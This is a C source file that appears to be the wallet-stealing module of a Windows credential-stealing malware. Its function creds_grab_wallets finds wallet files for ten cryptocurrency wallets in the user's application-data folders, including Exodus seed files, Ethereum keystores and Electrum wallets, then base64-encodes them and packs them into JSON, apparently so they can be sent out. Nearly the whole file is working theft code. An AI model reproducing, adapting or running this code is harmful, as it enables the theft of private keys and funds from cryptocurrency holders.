#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <shlobj.h>

/* ── Crypto wallet extraction ─────────────────────────────────────────
   Scans for desktop wallet files and base64-encodes key material.
   Targets: Zcash, Armory, Bytecoin, Jaxx, Exodus, Ethereum,
            Electrum, Atomic, Guarda, Coinomi                          */

#define WALLET_FILE_MAX   (512 * 1024)   /* 512 KB per file  */
#define WALLET_TOTAL_MAX  (2 * 1024 * 1024) /* 2 MB per wallet */

/* Helper: build path from env var + suffix */
static int build_path(char *out, size_t cap, const char *env, const char *suffix) {
    const char *base = getenv(env);
    if (!base) return -1;
    snprintf(out, cap, "%s\\%s", base, suffix);
    return 0;
}

/* Helper: check if file/dir exists */
static int path_exists(const char *path) {
    DWORD attrs = GetFileAttributesA(path);
    return (attrs != INVALID_FILE_ATTRIBUTES);
}

/* Read file up to max_bytes, return base64-encoded malloc'd string. NULL on failure. */
static char *read_file_b64(const char *path, size_t max_bytes) {
    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return NULL;

    DWORD fsize = GetFileSize(hFile, NULL);
    if (fsize == 0 || fsize > (DWORD)max_bytes) {
        CloseHandle(hFile);
        return NULL;
    }

    uint8_t *data = (uint8_t *)malloc(fsize);
    if (!data) { CloseHandle(hFile); return NULL; }

    DWORD bytesRead;
    if (!ReadFile(hFile, data, fsize, &bytesRead, NULL) || bytesRead == 0) {
        free(data);
        CloseHandle(hFile);
        return NULL;
    }
    CloseHandle(hFile);

    size_t b64_len = 0;
    char *b64 = base64_encode(data, bytesRead, &b64_len);
    free(data);
    return b64;
}

/* ── Per-wallet grabbers ──────────────────────────────────────────── */

typedef struct {
    const char *name;       /* display name        */
    const char *env;        /* environment variable */
    const char *subpath;    /* path under env var   */
} wallet_def_t;

/* Grab a single named file from a wallet directory */
static void grab_single_file(json_buf_t *j, const char *wallet_name,
                             const char *dir, const char *filename) {
    char path[MAX_PATH];
    snprintf(path, sizeof(path), "%s\\%s", dir, filename);
    if (!path_exists(path)) return;

    char *b64 = read_file_b64(path, WALLET_FILE_MAX);
    if (!b64) return;

    jb_begin_obj(j);
    jb_kv(j, "name", wallet_name);
    jb_begin_arr(j, "files");
    jb_begin_obj(j);
    jb_kv(j, "name", filename);
    jb_kv(j, "data", b64);
    jb_end_obj(j);
    jb_end_arr(j);
    jb_end_obj(j);

    free(b64);
}

/* Grab all files matching a wildcard pattern from a wallet directory.
   Respects per-file and per-wallet size caps. */
static void grab_wildcard_files(json_buf_t *j, const char *wallet_name,
                                const char *dir, const char *pattern) {
    char search[MAX_PATH];
    snprintf(search, sizeof(search), "%s\\%s", dir, pattern);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    jb_begin_obj(j);
    jb_kv(j, "name", wallet_name);
    jb_begin_arr(j, "files");

    size_t total = 0;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (fd.nFileSizeLow > WALLET_FILE_MAX) continue;
        if (total + fd.nFileSizeLow > WALLET_TOTAL_MAX) break;

        char filepath[MAX_PATH];
        snprintf(filepath, sizeof(filepath), "%s\\%s", dir, fd.cFileName);

        char *b64 = read_file_b64(filepath, WALLET_FILE_MAX);
        if (!b64) continue;

        jb_begin_obj(j);
        jb_kv(j, "name", fd.cFileName);
        jb_kv(j, "data", b64);
        jb_end_obj(j);

        total += fd.nFileSizeLow;
        free(b64);
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);

    jb_end_arr(j);
    jb_end_obj(j);
}

/* Grab multiple named files from a wallet directory */
static void grab_named_files(json_buf_t *j, const char *wallet_name,
                             const char *dir, const char **filenames, int count) {
    /* Check if any file exists first */
    int found = 0;
    for (int i = 0; i < count; i++) {
        char path[MAX_PATH];
        snprintf(path, sizeof(path), "%s\\%s", dir, filenames[i]);
        if (path_exists(path)) { found = 1; break; }
    }
    if (!found) return;

    jb_begin_obj(j);
    jb_kv(j, "name", wallet_name);
    jb_begin_arr(j, "files");

    size_t total = 0;
    for (int i = 0; i < count; i++) {
        char path[MAX_PATH];
        snprintf(path, sizeof(path), "%s\\%s", dir, filenames[i]);

        char *b64 = read_file_b64(path, WALLET_FILE_MAX);
        if (!b64) continue;

        /* Approximate original size from b64 length */
        size_t approx = strlen(b64) * 3 / 4;
        if (total + approx > WALLET_TOTAL_MAX) { free(b64); break; }

        jb_begin_obj(j);
        jb_kv(j, "name", filenames[i]);
        jb_kv(j, "data", b64);
        jb_end_obj(j);

        total += approx;
        free(b64);
    }

    jb_end_arr(j);
    jb_end_obj(j);
}

/* ── Main wallet grabber ──────────────────────────────────────────── */

void creds_grab_wallets(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "wallets");

    char dir[MAX_PATH];

    /* 1. Zcash — wallet.dat */
    if (build_path(dir, sizeof(dir), "APPDATA", "Zcash") == 0 && path_exists(dir))
        grab_single_file(j, "Zcash", dir, "wallet.dat");

    /* 2. Armory — *.wallet */
    if (build_path(dir, sizeof(dir), "APPDATA", "Armory") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Armory", dir, "*.wallet");

    /* 3. Bytecoin — *.wallet */
    if (build_path(dir, sizeof(dir), "APPDATA", "bytecoin") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Bytecoin", dir, "*.wallet");

    /* 4. Jaxx — IndexedDB ldb files */
    if (build_path(dir, sizeof(dir), "APPDATA", "com.liberty.jaxx\\IndexedDB") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Jaxx", dir, "*.ldb");

    /* 5. Exodus — seed.seco + passphrase.json */
    if (build_path(dir, sizeof(dir), "APPDATA", "Exodus\\exodus.wallet") == 0 && path_exists(dir)) {
        const char *exodus_files[] = { "seed.seco", "passphrase.json" };
        grab_named_files(j, "Exodus", dir, exodus_files, 2);
    }

    /* 6. Ethereum — keystore JSON files */
    if (build_path(dir, sizeof(dir), "APPDATA", "Ethereum\\keystore") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Ethereum", dir, "*.json");

    /* 7. Electrum — default_wallet */
    if (build_path(dir, sizeof(dir), "APPDATA", "Electrum\\wallets") == 0 && path_exists(dir))
        grab_single_file(j, "Electrum", dir, "default_wallet");

    /* 8. Atomic — LevelDB ldb files */
    if (build_path(dir, sizeof(dir), "APPDATA", "atomic\\Local Storage\\leveldb") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Atomic", dir, "*.ldb");

    /* 9. Guarda — LevelDB ldb files */
    if (build_path(dir, sizeof(dir), "APPDATA", "Guarda\\Local Storage\\leveldb") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Guarda", dir, "*.ldb");

    /* 10. Coinomi — *.wallet (LOCALAPPDATA) */
    if (build_path(dir, sizeof(dir), "LOCALAPPDATA", "Coinomi\\Coinomi\\wallets") == 0 && path_exists(dir))
        grab_wildcard_files(j, "Coinomi", dir, "*.wallet");

    jb_end_arr(j);
}
